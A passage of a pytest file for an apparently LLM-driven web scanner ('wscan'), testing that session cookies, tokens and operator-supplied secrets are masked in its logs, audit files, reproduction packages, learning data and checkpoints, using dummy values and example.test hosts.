        ([], ""), (None, "cookies_result_null"), ({"a": 1}, "cookies_result_type:dict"),
        ([None], "invalid_cookie_entry:NoneType"),
    ):
        got = asyncio.run(capture_browser_cookies(SimpleNamespace(cookies=lambda r=raw: r)))
        assert got == ([], reason), raw


_JWT = "eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.c2ln"
_SIGNED = "s%3AdummySigned.c2lnbmF0dXJl"


@pytest.mark.parametrize("name", ["jwt", "sid", "connect.sid", "PHPSESSID"])
@pytest.mark.parametrize("value", [_JWT, _SIGNED])
def test_session_cookie_names_and_signed_values_are_registered(name, value):
    from wscan.agent_page_bridge import extract_session_secret_values, session_cookie_secrets

    assert extract_session_secret_values([{"key": name, "value": value}]) == (value,)
    assert session_cookie_secrets([{"name": name, "value": value}]) == [value]


def test_jwt_shape_and_name_list_do_not_widen_to_ordinary_values():
    """普通の名前の JWT は伏せ、普通の名前・部分一致・対象 URL は伏せない。"""
    from wscan.agent_page_bridge import extract_session_secret_values, session_cookie_secrets

    assert extract_session_secret_values([{"key": "state", "value": _JWT}]) == (_JWT,)
    assert session_cookie_secrets([{"name": "state", "value": _JWT}]) == [_JWT]
    for name, value in (
        ("view", "English"), ("lang", "English"), ("user", "administrator"),
        ("login", "administrator"), ("sidebar", "collapsed"), ("state", "see " + _JWT),
    ):
        assert extract_session_secret_values([{"key": name, "value": value}]) == (), name
        assert session_cookie_secrets([{"name": name, "value": value}]) == [], name
    target = ["https://app.example.test/admin"]
    planted = "https://app.example.test/admin"
    assert extract_session_secret_values(
        [{"key": "sid", "value": planted}], target_urls=target) == ()
    assert session_cookie_secrets(
        [{"name": "sid", "value": planted}], target_urls=target) == []


def test_page_values_longer_than_limit_are_not_registered():
    from wscan.agent_page_bridge import extract_session_secret_values, session_cookie_secrets

    at_limit, over = "a1" * 32768, "a1" * 32768 + "x"
    assert extract_session_secret_values([{"key": "session", "value": at_limit}]) == (at_limit,)
    assert extract_session_secret_values([{"key": "session", "value": over}]) == ()
    assert session_cookie_secrets([{"name": "session", "value": over}]) == []


def test_registering_known_values_does_not_rebuild_mask_rules():
    from wscan import output_masks

    with output_masks.scope():
        output_masks.add_values(["dummy-known-value"])
        rules = output_masks.current_rules()
        output_masks.add_values(["dummy-known-value", "abc"])
        assert output_masks.current_rules() is rules
        output_masks.add_values(["dummy-known-value", "dummy-second-value"])
        assert output_masks.mask("dummy-second-value dummy-known-value").count("dummy") == 0


@pytest.mark.parametrize("mode", ["run", "run_recon"])
def test_failed_resume_masks_new_files_and_keeps_previous_artifacts(tmp_path, mode):
    """再開が失敗しても、今回書いた成果物は掃き出し、前の実行の成果物は 1 byte も変えない。"""
    import os
    import time
    from unittest.mock import AsyncMock, patch
    from wscan import output_masks
    from wscan.agent_engine import AgentEngine
    from wscan.llm_agent_browser import AgentScanResult

    secret = "dummy-resume-token-987"
    run_dir = tmp_path / "run"
    run_dir.mkdir()
    old = {"evidence.json": f"old {secret}".encode(), "agent_state.json": b"{}"}
    past = time.time() - 3600
    for name, content in old.items():
        (run_dir / name).write_bytes(content)
        os.utime(run_dir / name, (past, past))

    result = AgentScanResult(
        target_url="https://app.example.test", findings=[], steps_taken=1,
        success=False, final_summary="", error="boom",
    )
    result.preserve_existing_artifacts = mode == "run_recon"

    async def _run_and_write():
        # 実行中に取得した token と同じ経路で登録し、伏せずに書いたファイルを終了時の掃き出しに任せる。
        output_masks.add_values([secret])
        (run_dir / "agent_events.jsonl").write_text(f"new {secret}", encoding="utf-8")
        return result

    with patch("wscan.llm_agent_browser.AgentBrowserScanner") as cls:
        inst = cls.return_value
        inst.run = AsyncMock(side_effect=_run_and_write)
        inst._network_guard_errors = ()
        inst._observability_notes = ()
        inst._collect_session_secrets = lambda: ()
        engine = AgentEngine(
            "https://app.example.test", checks=["xss"], output_dir=str(run_dir),
            open_report=False, resume=True,
        )
        if mode == "run":
            asyncio.run(engine.run())
        else:
            with pytest.raises(RuntimeError):
                asyncio.run(engine.run_recon())

    assert secret not in (run_dir / "agent_events.jsonl").read_text(encoding="utf-8")
    for name, content in old.items():
        assert (run_dir / name).read_bytes() == content


def test_user_cookie_is_registered_before_first_output_by_engine_and_scanner(tmp_path):
    """利用者指定の Cookie は、engine の範囲に入った時点と scanner の最初の出力前に伏せる。"""
    from wscan import output_masks
    from wscan.agent_engine import AgentEngine

    secret = "dummy-user-cookie-early-3"
    headers = {"Cookie": f"locale={secret}"}
    engine = AgentEngine(
        "https://app.example.test", checks=["xss"], extra_headers=headers,
        output_dir=str(tmp_path / "out"), open_report=False,
    )
    with engine._registered_secret_values():
        assert output_masks.mask(secret) != secret

    scanner = AgentBrowserScanner(
        "https://app.example.test", checks=["xss"], extra_headers=headers)
    seen = []

    async def _first_output():
        seen.append((output_masks.mask(secret) != secret,
                     secret in scanner._collect_session_secrets()))

    scanner._run_scanner = _first_output
    asyncio.run(scanner.run())
    assert seen == [(True, True)]


@pytest.mark.parametrize("kind", ["token", "cookie"])
def test_long_page_value_keeps_audit_log_and_is_swept_from_artifacts(tmp_path, kind):
    """上限超の対象ページ由来の値は url_scope に入れず、監査ログを潰さずに掃き出しで伏せる。"""
    from urllib.parse import quote
    from wscan import output_masks, url_scope
    from wscan.agent_engine import AgentEngine
    from wscan.request_logger import RequestLogger

    long = "dummy-long-" + "aB3x+/=" * 700
    out = tmp_path / "out"
    engine = AgentEngine(
        "https://app.example.test", checks=["xss"], output_dir=str(out), open_report=False,
        auth_pass="dummy-configured-password",
    )
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])
    with engine._registered_secret_values():
        if kind == "token":
            scanner._register_captured_tokens([{"key": "session", "value": long}])
        else:
            scanner._register_cookie_secrets([{"name": "session", "value": long}])
        assert scanner._collect_session_secrets() == (long,)
        assert url_scope.redact_secret_values("ordinary body", encoded_layers=2) == "ordinary body"
        assert output_masks.mask(long) != long
        logger = RequestLogger(out)
        logger.log_payload("q", f"ordinary {long} {quote(long, safe='')}", "xss", url="https://app.example.test/")
        (out / "requests.jsonl").write_text(json.dumps({"body": f"ordinary {long}"}) + "\n")
    for name in ("requests.jsonl", logger.payload_path.name):
        text = (out / name).read_text()
        assert "ordinary" in text, name
        assert long not in text and quote(long, safe="") not in text, name


def test_long_operator_value_stays_registered_in_url_scope():
    """利用者指定の長い値は url_scope に登録し続ける（超過時は全文を伏せる今の動き）。"""
    from wscan import url_scope

    long = "dummy-operator-" + "aB3x" * 1200
    scanner = AgentBrowserScanner(
        "https://app.example.test", checks=["xss"], extra_headers={"Cookie": f"c={long}"})
    seen = []

    async def _inside():
        seen.append(url_scope.redact_secret_values("body", encoded_layers=2))

    scanner._run_scanner = _inside
    asyncio.run(scanner.run())
    assert seen == ["[REDACTED]"]


_JSON_COOKIE = '{"uid": 1, "key": "dummy json value"}'


@pytest.mark.parametrize("value", [
    _JSON_COOKIE, f'"{_JSON_COOKIE}"', "%7B%22uid%22%3A%201%7D", "%5B%22dummy%22%5D", '%7B"uid": 1%7D',
])
@pytest.mark.parametrize("cookie", [{"name": "zz", "httpOnly": True}, {"name": "session"}])
def test_json_shaped_session_cookie_is_registered_whole(cookie, value):
    from wscan import output_masks
    from wscan.agent_page_bridge import session_cookie_secrets

    got = session_cookie_secrets([{**cookie, "value": value}])
    assert value in got
    with output_masks.scope():
        output_masks.add_values(got)
        assert value not in output_masks.mask(value)
        assert value not in output_masks.mask(json.dumps(value))


def test_json_cookie_rule_does_not_widen_to_ordinary_values():
    from wscan.agent_page_bridge import session_cookie_secrets

    assert session_cookie_secrets([
        {"name": "prefs", "value": '{"theme": "dark"}'},
        {"name": "zz", "value": "see the docs", "httpOnly": True},
        {"name": "session", "value": "{}", "httpOnly": True},
    ]) == []


def test_many_page_cookies_do_not_blank_the_audit_log(tmp_path):
    """単体では上限内の値が多数あっても、無関係な監査本文は残り、各値は伏せる。"""
    from wscan import output_masks, url_scope
    from wscan.request_logger import RequestLogger

    values = [f"dummy-{i:02d}-" + "aB3x" * 200 for i in range(30)]
    scanner = AgentBrowserScanner("https://app.example.test", checks=["xss"])
    with url_scope.secret_scope(), output_masks.scope():
        scanner._register_cookie_secrets(
            [{"name": f"c{i}", "value": v, "httpOnly": True} for i, v in enumerate(values)])
        logger = RequestLogger(tmp_path)
        logger.log_http({"request": {"method": "POST", "url": "https://app.example.test/",
                                     "post_data": "note=ordinary audit body " + values[7]}},
                        record_probe=False)
    text = logger.http_path.read_text()
    assert "ordinary audit body" in text
    assert values[7][:16] not in text


@pytest.mark.parametrize("encode", ["plain", "url", "json"])
def test_clipping_never_leaves_a_fragment_of_a_long_secret(tmp_path, encode):
    """上限をまたぐ長い値は、切る前に伏せる（POST 本文・画面用の本文・harness・passive）。"""
    from urllib.parse import quote
    from wscan import output_masks, request_logger
    from wscan.agent_harness import _redact_bounded
    from wscan.passive_observation import _redact_observed_text_for_queue, _redact_preview

    secret = 'k/"q\\+ =' + "aB3x9Zq7" * 4000
    form = {"plain": secret, "url": quote(secret, safe=""), "json": json.dumps(secret)[1:-1]}[encode]
    with output_masks.scope():
        output_masks.add_values([secret])
        post = "n=" + "a " * ((request_logger._MAX_POST_DATA - 100) // 2) + form
        logger = request_logger.RequestLogger(tmp_path)
        logger.log_http({"request": {"method": "POST", "url": "https://app.example.test/",
                                     "post_data": post}}, record_probe=False)
        shown = [
            request_logger.screen_exchange({"response": {"body": "ordinary " + form}})[1]["body"],
            _redact_bounded("ordinary " + form),
            _redact_observed_text_for_queue(
                "a " * 32000 + form, {}, {}, request_body=None, url=""),
            # 読み取り上限（65536 字）をまたぐ長い値。手前が伏せで縮み、断片が preview に出る
            *(_redact_preview(body, max_len=65536)[0]
              for long in ["ordinary " + form + "a " * 14000 + form]
              for body in (long, long.encode())),
        ]
    for text in [logger.http_path.read_text(), *shown]:
        assert form[:16] not in text and json.dumps(form)[1:17] not in text


def test_exits_without_url_scope_still_mask_page_values(tmp_path):
    """url_scope に無い値も、再現手順・学習データ・checkpoint の再開判定で漏れない。"""
    from wscan import output_masks, url_scope
    from wscan.payload_learning import PayloadLearner
    from wscan.reproduction import write_reproduction_package
    from wscan.scanners.base import Finding

    secret = "dummy-page-only-value-5566"
    finding = Finding(check_type="xss", url="https://app.example.test/", field_name="q",
                      payload=secret, severity="low", evidence=secret,
                      request={"method": "POST", "url": "https://app.example.test/", "post_data": secret})
    learner = PayloadLearner(str(tmp_path / "learn.json"))
    with url_scope.secret_scope(), output_masks.scope():
        output_masks.add_values([secret])
        write_reproduction_package([finding], tmp_path)
        learner.record("xss", f"<b>{secret}</b>", True)
        assert not learner._data["global"].get("xss")  # 記録の時点で入れない
    learner.record("xss", f"<i>{secret}</i>", True)  # 登録の前に記録した値は、保存で落とす
    with output_masks.scope():
        output_masks.add_values([secret])
        learner.save()
    for name in ("reproduction.json", "reproduce.sh", "learn.json"):
        assert secret not in (tmp_path / name).read_text(), name


@pytest.mark.parametrize("stored", ["[REDACTED:session_token]", "__redacted__"])
def test_resume_treats_either_redaction_mark_as_missing(tmp_path, stored):
    """伏せ字の形が変わっても、保存候補は欠けた値として再生成する。"""
    from wscan import output_masks, url_scope
    from wscan.checkpoint import CheckpointState, load_checkpoint, save_checkpoint
    from wscan.injection_point import InjectionPoint

    assert url_scope.has_secret_marker(stored) or output_masks.is_unresolved(stored)
    point = InjectionPoint(location="form", url="https://app.example.test/",
                           parameter_id="q", display_name="q", method="POST")
    state = CheckpointState()
    state.save_candidate_snapshot_ip(point, "xss", "adaptive", [f"x {stored}"], "llm")
    # 印を持たない旧い保存でも、値の形だけで欠けたと分かる
    for unit in state.candidate_snapshots.values():
        unit["adaptive"].pop("secret_redacted", None)
    assert state.get_candidate_snapshot_ip(point, "xss", "adaptive") == (False, None)
    assert state.is_candidate_regeneration_required_ip(point, "xss")
    loaded = load_checkpoint(save_checkpoint(tmp_path, state))
    assert loaded.get_candidate_snapshot_ip(point, "xss", "adaptive") == (False, None)
    assert loaded.is_candidate_regeneration_required_ip(point, "xss")


def test_value_registered_after_snapshot_marks_it_as_missing(tmp_path):
    from wscan import output_masks
    from wscan.checkpoint import CheckpointState, load_checkpoint, save_checkpoint
    from wscan.injection_point import InjectionPoint

    secret = "dummy-late-value-7788"
    point = InjectionPoint(location="form", url="https://app.example.test/",
                           parameter_id="q", display_name="q", method="POST")
    state = CheckpointState()
    with output_masks.scope():
        state.save_candidate_snapshot_ip(point, "xss", "adaptive", [f"x {secret}"], "llm")
        output_masks.add_values([secret])
        path = save_checkpoint(tmp_path, state)
    assert secret not in path.read_text()
    assert '"secret_redacted": true' in path.read_text()
    assert load_checkpoint(path).get_candidate_snapshot_ip(point, "xss", "adaptive") == (False, None)
